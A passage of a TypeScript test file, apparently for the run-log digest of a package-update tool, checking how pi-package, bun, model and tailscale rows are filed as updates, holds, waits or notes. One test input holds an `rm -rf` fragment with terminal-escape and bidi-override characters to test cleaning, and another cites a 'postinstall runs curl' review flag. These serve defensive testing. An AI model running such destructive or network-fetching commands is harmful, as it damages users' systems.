    const two = digest(`${QUIET}  pi-packages: agent-a: one FAILED (could not write the bundle of 1.1.0: npm ci rc=1: x; move /p/q away and run again); two FAILED (npm install rc=1)\n`);
    expect(section(two, "Waiting on you")).toBe("- pi-packages (agent-a): one FAILED (could not write the bundle of 1.1.0: npm ci rc=1: x; move /p/q away and run again)\n- pi-packages (agent-a): two FAILED (npm install rc=1)");
    const rb = digest(`${QUIET}  pi-packages: agent-a: one FAILED (the new copy failed review, rolled back to 1.0.0; /a/b could not be removed (rm rc=1): remove it by hand)\n`);
    expect(section(rb, "Waiting on you")).toBe("- pi-packages (agent-a): one FAILED (the new copy failed review, rolled back to 1.0.0; /a/b could not be removed (rm rc=1): remove it by hand)");
    // A continuation-looking fragment after a part whose parenthesis is closed is its own fragment.
    const cl = digest(`${QUIET}  pi-packages: agent-a: one FAILED (rc=1); fix it or remove it by hand\n`);
    expect(section(cl, "Waiting on you")).toBe("- pi-packages (agent-a): one FAILED (rc=1)\n- pi-packages (agent-a): fix it or remove it by hand");
    // An unknown continuation is never swallowed: it shows as its own fragment (still Waiting), and the update after it stays an update.
    const inv = digest(`${QUIET}  pi-packages: agent-a: one FAILED (a (b; an invented continuation; two 2.0.0 -> 2.1.0 updated\n`);
    expect(section(inv, "Updated")).toBe("- pi-packages (agent-a): two 2.0.0 -> 2.1.0");
    expect(section(inv, "Waiting on you")).toBe("- pi-packages (agent-a): one FAILED (a (b\n- pi-packages (agent-a): an invented continuation");
  });
  test("a FAILED reason with a '(' that never closes does not swallow the parts after it: an update, a hold with its waiver and a restart note stay their own items", () => {
    // Fails on: parenParts (digest.ts) joining every later fragment into an open FAILED (...) part, so the updated part left Updated, the held part lost its waiver line and the restart note was lost.
    const sha = "f".repeat(64);
    const d = digest(`${QUIET}  pi-packages: agent-a: one FAILED (npm said: ENOENT (no such file; three 3.0.0 -> 3.1.0 held (review FLAG: x) waive sha256 ${sha}; four FAILED (npm said: x (y; two 2.0.0 -> 2.1.0 updated; five FAILED (npm said: z (w; reload needed; six FAILED (rc=1); a plain note; seven FAILED (g (h; auto-update on: a, b (report only); eight FAILED (i (j; auto-update turned off: a, b; marketplace mk FAILED (refresh k); 3 local-scope not checked; nine unknown (l (m; ten FAILED (n (o; auto-update on: 2 FAILED (p)\n`);
    expect(section(d, "Updated")).toBe("- pi-packages (agent-a): two 2.0.0 -> 2.1.0");
    expect(section(d, "Held")).toBe("- three (agent-a, Pi package): review FLAG: x");
    const w = section(d, "Waiting on you");
    expect(w).toContain("--eco pi-package --name three --version 3.1.0");
    for (const f of ["one FAILED (npm said: ENOENT (no such file", "four FAILED (npm said: x (y", "five FAILED (npm said: z (w", "six FAILED (rc=1)", "a plain note", "auto-update on: a, b (report only)", "auto-update turned off: a, b", "marketplace mk FAILED (refresh k)", "3 local-scope not checked", "auto-update on: 2 FAILED (p)"]) expect(w).toContain(`- pi-packages (agent-a): ${f}`);
    expect(section(d, "Notes")).toBe("- pi-packages (agent-a): reload Pi sessions to load the updated packages\n- pi-packages (agent-a): nine unknown (l (m");
    expect(d).not.toContain("unrecognized");
    // lane.ts prints "(msg)" before "; fix it ...": a closed inner pair does not end the reason.
    const r = "FAILED (pi-package-verdicts.json cannot be read (EACCES: permission denied); fix it or remove it by hand; nothing was checked or written)";
    expect(section(digest(`${QUIET}  pi-packages: pi-package-verdicts.json: ${r}\n`), "Waiting on you")).toBe(`- pi-packages (pi-package-verdicts.json): ${r}`);
  });
  test("the pi-packages rows read like the plugins rows: '1 current' is nothing, updates, holds with the pi waiver, failures and notes, never unrecognized", () => {
    // Fails on: piRow handling in renderDigest (digest.ts) and RunBlock.pi (prev-log.ts): every pi-packages row was shown as an unrecognized line.
    const quiet = digest(`${QUIET}  mas:  not checked — the App Store phase is not in oupdate\n  pi-packages: config.json: 1 current\n`);
    expect(quiet).not.toContain("unrecognized");
    expect(section(quiet, "Waiting on you")).toBe("Nothing waits on you.");
    const row = "agent-a: 2 current; one 1.0.0 -> 1.1.0 updated; two 2.0.0 -> 2.1.0 held (review FLAG: quoted line) waive sha256 ffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffff; three FAILED (npm install rc=1); four unknown (not an npm entry); 1 project-scope not checked; reload needed";
    const d = digest(`${QUIET}  mas:  not checked — the App Store phase is not in oupdate\n  pi-packages: ${row}\n`);
    expect(d).not.toContain("unrecognized");
    expect(section(d, "Updated")).toBe("- pi-packages (agent-a): one 1.0.0 -> 1.1.0");
    expect(section(d, "Held")).toBe("- two (agent-a, Pi package): review FLAG: quoted line");
    expect(section(d, "Waiting on you")).toBe(
      "- two (agent-a): read the package diff in the run log; to take it, `oupdate waive add --state-dir <apply.stateDir> --eco pi-package --name two --version 2.1.0 --sha256 ffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffff --reason <why> --who <you>`, and the next run updates it\n- pi-packages (agent-a): three FAILED (npm install rc=1)",
    );
    expect(section(d, "Notes")).toBe("- pi-packages (agent-a): four unknown (not an npm entry)\n- pi-packages (agent-a): 1 project-scope not checked\n- pi-packages (agent-a): reload Pi sessions to load the updated packages");
    // The pin lane's rows (extensions/pin.ts) share the line: a pin bump is an update and its restart part a note, a missing file a note, a held bump holds with the waiver, a refused verdict store waits.
    const pin = digest(`${QUIET}  pi-packages: pins.json: 1 current\n  pi-packages: pins.json: @example/ext 1.0.0 -> 1.1.0 updated; new pin applies at the next launch\n  pi-packages: settings.json: no settings.json\n  pi-packages: other.json: no other.json\n`);
    expect(pin).not.toContain("unrecognized");
    expect(section(pin, "Updated")).toBe("- pi-packages (pins.json): @example/ext 1.0.0 -> 1.1.0");
    expect(section(pin, "Waiting on you")).toBe("Nothing waits on you.");
    expect(section(pin, "Notes")).toBe("- pi-packages (pins.json): new pin applies at the next launch\n- pi-packages (settings.json): no settings.json\n- pi-packages (other.json): no other.json");
    // A dry run of a pin lane that reviews adds what the real run would do with each pin's bundle (pin.ts prepare): one found there says nothing, one it would write is a note.
    const dry = digest(`${QUIET}  pi-packages: pins.json: 2 current; @example/ext@1.0.0 bundle present; would write bundle of @example/other@2.0.0\n  pi-packages: agent-a: 1 current; one 1.0.0 -> 1.1.0 behind (dry run)\n`);
    expect(dry).not.toContain("unrecognized");
    expect(section(dry, "Waiting on you")).toBe("Nothing waits on you.");
    expect(section(dry, "Notes")).toBe("- pi-packages (pins.json): would write bundle of @example/other@2.0.0");
    const held = digest(`${QUIET}  pi-packages: pins.json: @example/ext 1.0.0 -> 1.1.0 held (review FLAG: quoted line) waive sha256 ${"e".repeat(64)}\n  pi-packages: pi-package-verdicts.json: FAILED (pi-package-verdicts.json is not a verdict list, fix it or remove it by hand, nothing was checked or written)\n`);
    expect(section(held, "Held")).toBe("- @example/ext (pins.json, Pi package): review FLAG: quoted line");
    expect(section(held, "Waiting on you")).toContain("--eco pi-package --name @example/ext --version 1.1.0");
    expect(section(held, "Waiting on you")).toContain("- pi-packages (pi-package-verdicts.json): FAILED (pi-package-verdicts.json is not a verdict list");
    expect(held).not.toContain("unrecognized");
    // A row with no ": " is shown, not dropped; the plugins rows keep their own wording.
    expect(section(digest(`${QUIET}  pi-packages: FAILED\n`), "Waiting on you")).toBe("- pi-packages: FAILED");
    expect(section(digest(`${QUIET}  plugins: p: restart sessions to apply\n`), "Notes")).toBe("- plugins (p): restart Claude Code sessions to load the updated plugins");
  });
  test("summaryLines: a bun row after the plugins rows, only when given", () => {
    // Fails on: the bun row in summaryLines (run-steps.ts): the bun lane's status was dropped.
    expect(summaryLines("studio", false, "b", "n", "m", undefined, undefined, undefined, ["p1: 1 current"], "upgraded: @example/cli").slice(-2)).toEqual(["  plugins: p1: 1 current", "  bun:  upgraded: @example/cli"]);
    expect(summaryLines("studio", false, "b", "n", "m")).toHaveLength(5);
  });
  test("a bun row reads like the npm lane: updates under bun, a batch hold names bun, no unrecognized line", () => {
    // Fails on: the bun lane in readRunBlock (prev-log.ts) and readLine/partFor (digest.ts): the row was unrecognized.
    const up = digest(`${QUIET}  bun:  upgraded: @example/cli\n`);
    expect(up).not.toContain("unrecognized");
    expect(section(up, "Updated")).toBe("- bun: @example/cli");
    const held = digest(`${QUIET}  bun:  FLAGGED — FLAG: postinstall runs curl; ERROR — x\n`);
    expect(section(held, "Held")).toBe("- bun (whole batch): postinstall runs curl; ERROR — x");
  });
  test("summaryLines: a plugins row per profile, after containers", () => {
    // Fails on: the plugins rows in summaryLines (run-steps.ts): the rows were dropped.
    expect(summaryLines("studio", false, "b", "n", "m", "images within 21d", undefined, undefined, ["p1: 1 current", "p2: 0 current"]).slice(-3)).toEqual(["  containers: images within 21d", "  plugins: p1: 1 current", "  plugins: p2: 0 current"]);
  });
  test("the reviewer line: a reviewer that cannot answer waits on the reader, once, never as an unrecognized line", () => {
    // Fails on: the reviewer reading in renderDigest (digest.ts) and RunBlock.reviewer (prev-log.ts): the line was shown as unrecognized.
    const text = "model example-model unavailable (404): reviews will hold; fix the reviewer config";
    const d = digest(`${QUIET}  mas:  not checked — the App Store phase is not in oupdate\n  reviewer: ${text}\n`);
    expect(section(d, "Waiting on you")).toBe(`- reviewer: ${text}`);
    expect(d).not.toContain("unrecognized");
    expect(section(digest(`${QUIET}  mas:  not checked — the App Store phase is not in oupdate\n`), "Waiting on you")).toBe("Nothing waits on you.");
  });
  test("summaryLines: a reviewer row comes last, only when given", () => {
    expect(summaryLines("studio", false, "b", "n", "m", undefined, "model x unavailable (404): reviews will hold; fix the reviewer config").at(-1)).toBe("  reviewer: model x unavailable (404): reviews will hold; fix the reviewer config");
    expect(summaryLines("studio", false, "b", "n", "m")).toHaveLength(5);
  });
  test("summaryLines: a containers lane is the fifth row, one line; none given adds no row", () => {
    expect(summaryLines("studio", false, "nothing to update", "nothing to update", "m", "STALE image a/b:1 30d old\n=== x")).toEqual([
      "", "=== studio summary ===", "  brew: nothing to update", "  npm:  nothing to update", "  mas:  m", "  containers: STALE image a/b:1 30d old === x",
    ]);
    expect(summaryLines("studio", false, "b", "n", "m")).toHaveLength(5);
  });
  test("a status with line breaks is written as one line per lane, so no continuation can end or hide the block", () => {
    const lines = summaryLines("studio", false, "FLAGGED — FLAG: first half\n=== second half\n  npm: FAILED — foo", "nothing to update", "not checked — the App Store phase is not in oupdate");
    expect(summaryLines("studio", false, "FLAGGED — FLAG: a\rb\u2028c\u2029d\r\ne", "nothing to update", "m")[2]).toBe("  brew: FLAGGED — FLAG: a b c d e");
    expect(lines).toEqual([
      "",
      "=== studio summary ===",
      "  brew: FLAGGED — FLAG: first half === second half npm: FAILED — foo",
      "  npm:  nothing to update",
      "  mas:  not checked — the App Store phase is not in oupdate",
    ]);
    const text = digest(lines.join("\n"));
    expect(section(text, "Waiting on you")).toContain("first half === second half");
    expect(section(text, "Waiting on you")).not.toContain("Nothing waits");
  });

  test("holds read before an ABORTED line in the run body still show", () => {
    const text = digest("  excluding foo (CASK_EXCLUDE)\n[notify] ⚠️ studio Type B FLAG — wget\n=== ABORTED: oupdate on studio got SIGTERM — this run did NOT complete ===\n=== studio summary ===\n  brew: FLAGGED (see notifications)\n  npm:  nothing to update\n");
    expect(section(text, "Held")).toContain("foo: excluded in your config");
    expect(section(text, "Held")).toContain("wget:");
    expect(section(text, "Waiting on you")).toContain("the run was stopped");
  });

  test("a release-check note that starts with spaces or a colon does not crash the digest", () => {
    expect(() => digest("=== studio summary ===\n  brew: nothing to update; release check:  foo FAIL\n")).not.toThrow();
    expect(() => digest("=== studio summary ===\n  brew: nothing to update; release check: : FAIL\n")).not.toThrow();
  });

  test("reviewer text quoting a Type B notice does not hide a formula hold", () => {
    const text = digest("  wget: review FLAG: says [notify] ⚠️ studio Type B FLAG — wget (app bundle)\n[notify] ⚠️ studio Type B FLAG — wget\n=== studio summary ===\n  brew: FLAGGED (see notifications)\n  npm:  nothing to update\n");
    expect(section(text, "Waiting on you")).toContain("`brew upgrade wget`");
  });

  test("an app hold reason that contains a semicolon is kept whole", () => {
    const text = digest("=== studio summary ===\n  brew: nothing approved for upgrade; myapp held: release surface — manual review: a.sh: binary file added or changed; b.yml: new workflow step\n");
    expect(section(text, "Held")).toBe("- myapp: release surface — manual review: a.sh: binary file added or changed; b.yml: new workflow step");
    expect(text).not.toContain("unrecognized");
  });

  test("a part after an app hold that is no finding shows as unrecognized", () => {
    const text = digest("=== studio summary ===\n  brew: nothing approved for upgrade; myapp held: tag v2 is not in the project's source; BRAND NEW writer part\n");
    expect(section(text, "Held")).toBe("- myapp: tag v2 is not in the project's source");
    expect(section(text, "Waiting on you")).toBe("- unrecognized: BRAND NEW writer part");
  });

  test("tap-approval text that is not a tap item is shown, never dropped", () => {
    const text = digest("=== studio summary ===\n  brew: FLAGGED — awaiting tap approval: garbage; one/tap (alpha 1.0→1.1, review: n/a) — approve a tap by adding it to taps.tsv; odd (thing here)\n");
    expect(section(text, "Held")).toBe("- alpha: its tap one/tap is not approved yet");
    expect(section(text, "Waiting on you")).toBe(
      "- unrecognized: garbage\n- alpha: add the tap one/tap to the approved-taps file to let the next run review it\n- unrecognized: odd (thing here)",
    );
  });

  // Linear takes milliseconds here; the old quadratic pattern took several seconds.
  test("a STUCK part of many unclosed entries stays fast", () => {
    const lap = lapTimer();
    digest(`=== studio summary ===\n  brew: STUCK: ${"a=1(1 runs, since x".repeat(20000)}\n`);
    expect(lap()).toBeLessThan(2500);
  }, 30_000);

  test("an unrecognized part waits on you, cleaned, one line and capped", () => {
    const text = digest(`=== studio summary ===\n  brew: upgraded: wget; BRAND NEW thing \u001b[31m\`rm -rf\`‮ ${"z".repeat(400)}\n`);
    const w = section(text, "Waiting on you");
    expect(w.startsWith("- unrecognized: BRAND NEW thing 'rm -rf' zzz")).toBe(true);
    expect(w).not.toMatch(/[\u001b‮`]/);
    expect([...w].length).toBeLessThan(240);
    expect(text).not.toContain("Nothing waits on you.");
  });
});


describe("the models rows (OUP-691)", () => {
  const rows = ["/srv/models: 3 models", "model org-a/alpha: on disk 1111111, hub 3333333", "model org-b/beta: on disk 2222222, hub 2222222", "model org-c/gamma: on disk 4444444, hub unchecked (rate limited)", '1 model with source unknown (no download record; to record one by hand, add it to apply.models.sources in the config as "<folder>": "<org>/<model>"): delta', "candidate quants for org-a/alpha: q-org/base-4bit"];
  test("summaryLines writes one models: line per row, and the previous-log reader keeps them", () => {
    // Fails on: the models rows in summaryLines (run-steps.ts) or the models reader in prev-log.ts.
    const lines = summaryLines("studio", false, "b", "n", "m", undefined, undefined, undefined, undefined, undefined, undefined, rows);
    expect(lines.filter((l) => l.startsWith("  models: "))).toEqual(rows.map((r) => `  models: ${r}`));
    expect(summaryLines("studio", false, "b", "n", "m")).toHaveLength(5);
    expect(readRunBlock(lines, 1, { host: "studio", end: () => false }).models).toEqual(rows);
  });
  test("the digest notes a newer release and what could not be told; a current model and the folder count add nothing", () => {
    const d = digest(`${QUIET}${rows.map((r) => `  models: ${r}\n`).join("")}`);
    expect(section(d, "Notes")).toBe([
      "- models: org-a/alpha has a newer release on the hub (on disk 1111111, hub 3333333)",
      "- models: model org-c/gamma: on disk 4444444, hub unchecked (rate limited)",
      '- models: 1 model with source unknown (no download record; to record one by hand, add it to apply.models.sources in the config as "\\<folder>": "\\<org>/\\<model>"): delta',
      "- models: candidate quants for org-a/alpha: q-org/base-4bit",
    ].join("\n"));
    expect(d).not.toContain("org-b/beta");
    expect(section(d, "Waiting on you")).toBe("Nothing waits on you.");
  });
});

describe("the one unknown-source row (OUP-693)", () => {
  test("a last name that reads like a folder count does not take the row out of the digest", () => {
    // Fails on: the folder-count filter in renderDigest (digest.ts): the row ends in a name, so it matched and was dropped whole.
    const d = digest(`${QUIET}  models: 1 model with source unknown (no download record): x: 2 models\n`);
    expect(section(d, "Notes")).toBe("- models: 1 model with source unknown (no download record): x: 2 models");
  });
});

describe("the models rows of a hand-recorded source (OUP-691)", () => {
  test("a model whose source was added by hand has no commit on disk to compare: its row stays in the summary and is no daily note in the digest", () => {
    // Fails on: the models rows in renderDigest (digest.ts): every hand-sourced model became a Note on every run.
    const d = digest(`${QUIET}  models: model org-y/solo: on disk unknown (source recorded by hand), hub 2222222\n`);
    expect(section(d, "Notes")).toBe("");
    expect(d).not.toContain("org-y/solo");
  });
  test("a hand-recorded row whose hub answer was not a commit (an unknown repo, an unchecked hub) stays a Note: only the answer that needs nothing is dropped", () => {
    // Fails on: the hand-recorded match (digest.ts) ending at "hub ", which dropped every answer, so a typo in the source or a hub that could not be asked was never shown.
    const unknown = digest(`${QUIET}  models: model org-y/solo: on disk unknown (source recorded by hand), hub unknown repo\n`);
    expect(section(unknown, "Notes")).toContain("models: model org-y/solo: on disk unknown (source recorded by hand), hub unknown repo");
    const unchecked = digest(`${QUIET}  models: model org-y/solo: on disk unknown (source recorded by hand), hub unchecked (rate limited)\n`);
    expect(section(unchecked, "Notes")).toContain("hub unchecked (rate limited)");
  });
});

describe("the shadow report reads the same run log", () => {
  test("an app-bundle flag is not counted as a flagged formula", () => {
    const log = "=== oupdate-shadow studio 2026-11-03 03:00 ===\n[notify] ⚠️ studio Type B FLAG — myapp (app bundle)\n[notify] ⚠️ studio Type B FLAG — tool (HEAD)\n=== studio summary ===\n  brew: FLAGGED (see notifications); myapp held: review FLAG\n";
    const s = parsePrevSummary(log, "studio", "shadow")!;
    expect(s.date).toBe("2026-11-03");
    expect(s.brew.flagged).toEqual(["tool"]);
  });

  test("another host's run header inside the body does not end the scan", () => {
    const log = "=== oupdate-shadow studio 2026-11-02 03:00 ===\n[notify] ⚠️ studio Type B FLAG — wget\n=== oupdate-shadow other 2026-11-03 03:00 ===\n=== studio summary ===\n  brew: FLAGGED (see notifications)\n";
    const s = parsePrevSummary(log, "studio", "shadow")!;
    expect(s.date).toBe("2026-11-02");
    expect(s.brew.flagged).toEqual(["wget"]);
  });
});

describe("the root-copy tailscale daemon part (OUP-701)", () => {
  const line = (part: string) => `=== studio summary ===\n  brew: nothing to update; ${part}\n`;
  const waits = (part: string) => section(digest(line(part)), "Waiting on you");
  test("intended and on the keg's version: a note, never a pinned-copy line", () => {
    // Fails on: no digest entry for "root copy": the part is unrecognized.
    const text = digest(line("root copy 1.80.2 (intended)"));
    expect(text).toContain("tailscale: the daemon runs from the configured root copy, version 1.80.2");
    expect(section(text, "Waiting on you")).toBe("Nothing waits on you.");
    expect(text).not.toContain("unrecognized");
    expect(text).not.toContain("pinned copy");
  });
  test("behind the keg: the root step is due, and it waits on you", () => {
    expect(waits("root copy 1.78.0 (intended), BEHIND the keg 1.80.2: root step due")).toBe("- tailscale: the daemon runs from the configured root copy, version 1.78.0, behind the keg 1.80.2: root step due");
    expect(digest(line("root copy 1.78.0 (intended), BEHIND the keg 1.80.2: root step due"))).not.toContain("unrecognized");
  });
  test("everything the step says besides a plain intended copy waits on you", () => {
    // Fails on: a root-copy text without its own entry (unrecognized), or one filed as a note.
    expect(waits("root copy job system/com.example.tailscaled is not running from /opt/tailscale-root/tailscaled-main")).toBe("- tailscale: the root copy's job system/com.example.tailscaled is not running from /opt/tailscale-root/tailscaled-main; check it");
    expect(waits("root copy job system/com.example.tailscaled could not be read")).toBe("- tailscale: the root copy's job system/com.example.tailscaled could not be read (launchctl print failed, timed out or showed no state or program); check it");
    expect(waits("root copy (version not read), not compared with the keg")).toBe("- tailscale: the root copy's version was not read, so it was not compared with the keg; check it");
    expect(waits("root copy 1.80.2, keg version not read, not compared")).toBe("- tailscale: the root copy runs 1.80.2; the keg's version was not read, so they were not compared");
    expect(waits("root copy 1.99.0, NEWER than the keg 1.80.2")).toBe("- tailscale: the root copy runs 1.99.0, newer than the keg 1.80.2 in use (after a keg rollback?); check it");
    // A revision of the same release cannot be acted on: a note, never a lasting item.
    expect(waits("root copy 1.80.2 (intended), keg revision _1 not compared")).toBe("Nothing waits on you.");
    expect(digest(line("root copy 1.80.2 (intended), keg revision _1 not compared"))).toContain("whether the root step is due is not known");
  });
  test("a tailscale check left open when the root copy was set up waits on you, with what to do", () => {
    // Fails on: the open-check note filed under Notes (the digest's RC_BAD does not match it).
    const text = "tailscale: a check of 1.80.2 from before the root copy is open: it is kept as it is, nothing is restarted, verified, uninstalled or recorded for it";
    expect(waits(`release check: ${text}`)).toBe("- tailscale: a check of 1.80.2 from before the root copy is open and is kept as it is; decide it or clear it by hand before removing tailscaleRootCopy (docs/tailscale-upgrades.md)");
    expect(digest(line(`release check: ${text}`))).not.toContain("unrecognized");
  });
  test("the root-copy flow's notes: a superseded release that ended is a note, one whose keg could not be put back and a setting that is gone wait on you, each in one line (OUP-701)", () => {
    // Fails on: digest.ts missing one of the patterns: the note is filed as "release check: ...; read the run log" (a FAIL-like word) or shown as unrecognized.
    const ended = "tailscale: 1.80.2 superseded by 1.80.3 before the root step ran, keg back on 1.78.0";
    expect(section(digest(line(`release check: ${ended}`)), "Notes")).toContain("tailscale: 1.80.2 was superseded by 1.80.3 before the root step ran; the keg is back on 1.78.0 and the check ended");
    expect(waits(`release check: ${ended}`)).toBe("Nothing waits on you.");
    const stuck = "tailscale: 1.80.2 superseded, not ended: brew link tailscale failed";
    expect(waits(`release check: ${stuck}`)).toBe("- tailscale: 1.80.2 was superseded but its keg could not be put back (brew link tailscale failed); the way out is in docs/tailscale-upgrades.md");
    const gone = "tailscale: apply.tailscaleRootCopy is gone while its root-copy check is open";
    expect(waits(`release check: ${gone}`)).toBe("- tailscale: a root-copy check is open but apply.tailscaleRootCopy is no longer set or its mark cannot be read; set it again or finish by hand (docs/tailscale-upgrades.md)");
    expect(waits("release check: tailscale: its root-copy mark cannot be read while its root-copy check is open")).toContain("no longer set or its mark cannot be read");
    expect(waits("release check: tailscale: the daemon runs 1.80.2, not 1.78.0: root restore needed")).toBe("- tailscale: the keg is back on 1.78.0 and the daemon runs 1.80.2: the root step has to restore the copy; the way out is in docs/tailscale-upgrades.md");
    // The waiting phase with the daemon on the new version but the job not read as running the copy (one line each), and the restored phase with the daemon on the old version from another program.
    expect(waits("release check: tailscale: waiting for the root step to 1.80.2 (the daemon answering runs 1.80.2, but the root copy job could not be read)")).toBe("- tailscale: the keg is on 1.80.2 and the daemon answering runs 1.80.2, but the root copy job could not be read; it is read again at the next run, and oUpdate restarts nothing and waits with no time limit (docs/tailscale-upgrades.md)");
    expect(waits("release check: tailscale: waiting for the root step to 1.80.2 (the root copy job could not be read)")).toBe("- tailscale: the keg is on 1.80.2, but the root copy job could not be read; it is read again at the next run, and oUpdate restarts nothing and waits with no time limit (docs/tailscale-upgrades.md)");
    expect(waits("release check: tailscale: waiting for the root step to 1.80.2 (the daemon answering runs 1.80.2, but the root copy job is not running)")).toBe("- tailscale: the keg is on 1.80.2 and the daemon answering runs 1.80.2, but the root copy job is not running: check the job; oUpdate restarts nothing and waits with no time limit (docs/tailscale-upgrades.md)");
    expect(waits("release check: tailscale 1.80.2 FAIL, keg rolled back to 1.78.0 (held), the daemon is on 1.78.0 but not from the root copy (the job runs /elsewhere/ts, not /opt/x/ts): check the job")).toBe("- tailscale: the keg is back on 1.78.0 and the daemon is on 1.78.0, but not from the root copy (the job runs /elsewhere/ts, not /opt/x/ts): check the job; the way out is in docs/tailscale-upgrades.md");
    const unread = "tailscale 1.80.2 FAIL, keg rolled back to 1.78.0 (held), the root copy job is not running, waiting for it";
    expect(waits(`release check: ${unread}`)).toBe("- tailscale: 1.80.2 failed and its keg is back on 1.78.0, but the root copy job is not running; the check waits with no limit and asks again every run: check the job and the daemon first, run the root step's restore only if the daemon is confirmed not on 1.78.0, or remove the pending record (docs/tailscale-upgrades.md)");
    // The job state decides: not running (or another program) is "check the job" and says the version could not be read too; "read again" is for an unread job or a running job with the version unread.
    expect(waits("release check: tailscale: waiting for the root step to 1.80.2 (the root copy job is not running and the daemon's version could not be read)")).toBe("- tailscale: the keg is on 1.80.2, but the root copy job is not running and the daemon's version could not be read: check the job; oUpdate restarts nothing and waits with no time limit (docs/tailscale-upgrades.md)");
    expect(waits("release check: tailscale: waiting for the root step to 1.80.2 (the daemon's version could not be read)")).toBe("- tailscale: the keg is on 1.80.2, but the daemon's version could not be read; it is read again at the next run, and oUpdate restarts nothing and waits with no time limit (docs/tailscale-upgrades.md)");
    expect(waits("release check: tailscale 1.80.2 FAIL, keg rolled back to 1.78.0 (held), the root copy job runs /a, not /b and the daemon's version could not be read, waiting for it")).toBe("- tailscale: 1.80.2 failed and its keg is back on 1.78.0, but the root copy job runs /a, not /b and the daemon's version could not be read; the check waits with no limit and asks again every run: check the job (it runs another program) and the daemon, or remove the pending record (docs/tailscale-upgrades.md)");
    expect(waits("release check: tailscale 1.80.2 FAIL, keg rolled back to 1.78.0 (held), its root-copy mark cannot be read, waiting for it")).toBe("- tailscale: 1.80.2 failed and its keg is back on 1.78.0, but its root-copy mark cannot be read; the check waits with no limit and asks again every run: fix the record's root-copy mark or remove the pending record (docs/tailscale-upgrades.md)");
    const gate = "tailscale 1.80.2 FAIL, rolled back to 1.78.0 (held), its check waits for its owner (the stale-keg scan did not run)";
    expect(waits(`release check: ${gate}`)).toBe("- tailscale: failed and rolled back to 1.78.0, but its check waits for its owner (the stale-keg scan did not run); no failure notice is sent for this wait, and it is asked again every run (docs/tailscale-upgrades.md)");
    // The gate's wait for a restored owner says "check the job" when the job is not running or runs another program (OUP-727), and not for a plain owner. Fails on: digest.ts stuckGate without the job test.
    const jobGate = (why: string) => `tailscale 1.80.2 FAIL, rolled back to 1.78.0 (held), its check waits for its owner (${why})`;
    expect(waits(`release check: ${jobGate("the root copy job is not running (the daemon answering runs 1.78.0)")}`)).toBe("- tailscale: failed and rolled back to 1.78.0, but its check waits for its owner (the root copy job is not running (the daemon answering runs 1.78.0)): check the job; no failure notice is sent for this wait, and it is asked again every run (docs/tailscale-upgrades.md)");
    expect(waits(`release check: ${jobGate("the root copy job runs /a, not /b and the daemon's version could not be read")}`)).toContain("not /b and the daemon's version could not be read): check the job; no failure notice");
    // Two long program paths must not cut the only advice (one() cuts a note at 200 characters). Fails on: the note going through one() whole.
    const longA = `/opt/example/${"a".repeat(120)}/tailscaled`, longB = `/opt/example/${"b".repeat(120)}/tailscaled`;
    const longJob = waits(`release check: tailscale: the keg is back on 1.78.0 and the daemon is on 1.78.0 but not from the root copy (the job runs ${longA}, not ${longB}): check the job`);
    expect(longJob).toContain("…: check the job; the way out is in docs/tailscale-upgrades.md");
    expect(longJob).not.toContain("check the job and the daemon");
    // Ordinary paths: the text is as before.
    expect(waits("release check: tailscale: the keg is back on 1.78.0 and the daemon is on 1.78.0 but not from the root copy (the job runs /a, not /b): check the job")).toBe("- tailscale: the keg is back on 1.78.0 and the daemon is on 1.78.0 but not from the root copy (the job runs /a, not /b): check the job; the way out is in docs/tailscale-upgrades.md");
    // The superseded release's keg is back and what was read of the copy is not "the old version from the copy" (OUP-727).
    expect(waits("release check: tailscale: the keg is back on 1.78.0, but the daemon's version could not be read")).toBe("- tailscale: the keg is back on 1.78.0, but the daemon's version could not be read; check the job and the daemon; the way out is in docs/tailscale-upgrades.md");
    expect(waits("release check: tailscale: the keg is back on 1.78.0, but the root copy job runs /a, not /b, its version 1.80.2: root restore needed")).toContain("the root step has to restore the copy");
    expect(waits("release check: tailscale: waiting for the root step to 1.80.2 (the daemon is on a third version 1.79.0) (the root copy job could not be read)")).toContain("(the daemon is on a third version, 1.79.0); it is read again");
    const unreadJob = "tailscale 1.80.2 FAIL, keg rolled back to 1.78.0 (held), the root copy job could not be read (the daemon answering runs 1.80.2), waiting for it";
    expect(waits(`release check: ${unreadJob}`)).toBe("- tailscale: 1.80.2 failed and its keg is back on 1.78.0, but the root copy job could not be read (the daemon answering runs 1.80.2); the check waits with no limit and asks again every run: read the job again (launchctl print) and the daemon, or remove the pending record (docs/tailscale-upgrades.md)");
    for (const t of [ended, stuck, gone, unread, unreadJob]) expect(digest(line(`release check: ${t}`))).not.toContain("unrecognized");
  });
  test("an open check with no version read is still a wait, not a note (OUP-711)", () => {
    // Fails on: the open-check pattern of digest.ts matching one word (`\\S+`): "an unread version" was filed under Notes.
    const text = "tailscale: a check of an unread version from before the root copy is open: it is kept as it is, nothing is restarted, verified, uninstalled or recorded for it";
    expect(waits(`release check: ${text}`)).toBe("- tailscale: a check of an unread version from before the root copy is open and is kept as it is; decide it or clear it by hand before removing tailscaleRootCopy (docs/tailscale-upgrades.md)");
  });
  test("the hold note of this host's turn and an open check in one line: no fragment is unrecognized, the open check still waits with what to do (OUP-711)", () => {
    // Fails on: run-brew.ts and tailscale-root-copy.ts writing "; " inside the hold note (the digest splits the line on it): the second half showed as "unrecognized: docs/...".
    const hold = "tailscale held at this host's turn: the root copy is on 1.80.2, the same release as the keg 1.80.2_1, a revision of the keg is not shown in the daemon's version, so whether the root step is due is not known (later hosts wait, see docs/tailscale-upgrades.md)";
    const open = "tailscale: a check of 1.80.2 from before the root copy is open: it is kept as it is, nothing is restarted, verified, uninstalled or recorded for it";
    const text = digest(`=== studio summary ===\n  brew: release check: ${hold}, ${open}\n`);
    expect(text).not.toContain("unrecognized");
    expect(section(text, "Waiting on you")).toBe("- tailscale: held at this host's turn, every later host waits (the root copy is on 1.80.2, the same release as the keg 1.80.2_1, a revision of the keg is not shown in the daemon's version, so whether the root step is due is not known); the way out is in docs/tailscale-upgrades.md\n- tailscale: a check of 1.80.2 from before the root copy is open and is kept as it is; decide it or clear it by hand before removing tailscaleRootCopy (docs/tailscale-upgrades.md)");
  });
  test("an earlier host that cannot be read waits on you by name and reason when it is a login or host key, beside another note (OUP-767)", () => {
    const hold = "tailscale: cannot read host-a (login-failed) and host-b (timeout) (later hosts wait, see docs/tailscale-upgrades.md)";
    const text = digest(`=== studio summary ===\n  brew: upgraded: other; release check: other waits: before says not now, ${hold}\n`);
